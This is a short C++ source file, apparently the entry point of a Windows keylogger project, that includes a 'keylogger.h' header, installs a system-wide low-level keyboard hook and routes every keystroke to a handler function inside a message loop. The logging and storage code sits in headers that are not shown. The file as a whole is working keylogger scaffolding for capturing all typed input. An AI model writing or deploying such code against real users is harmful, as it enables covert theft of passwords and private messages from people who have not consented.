#include <Windows.h>
#include <iostream>

#include "hook.h"
#include "keylogger.h"

LRESULT CALLBACK KeyboardProc(int nCode, WPARAM wParam, LPARAM lParam)
{
    if (nCode == HC_ACTION)
    {
        handle_keyboard_events(wParam, lParam);
    }

    return CallNextHookEx(nullptr, nCode, wParam, lParam);
}


void run_message_loop()
{
    MSG msg{};
    while (GetMessageW(&msg, nullptr, 0, 0) > 0)
    {
        TranslateMessage(&msg);
        DispatchMessageW(&msg);
    }
}

void initialize_hook(){
    Hook hook(WH_KEYBOARD_LL, KeyboardProc, nullptr, 0);

    std::cout << "Hook installed!\n";

    run_message_loop();

}

int main()
{
    initialize_hook();
    return 0;
}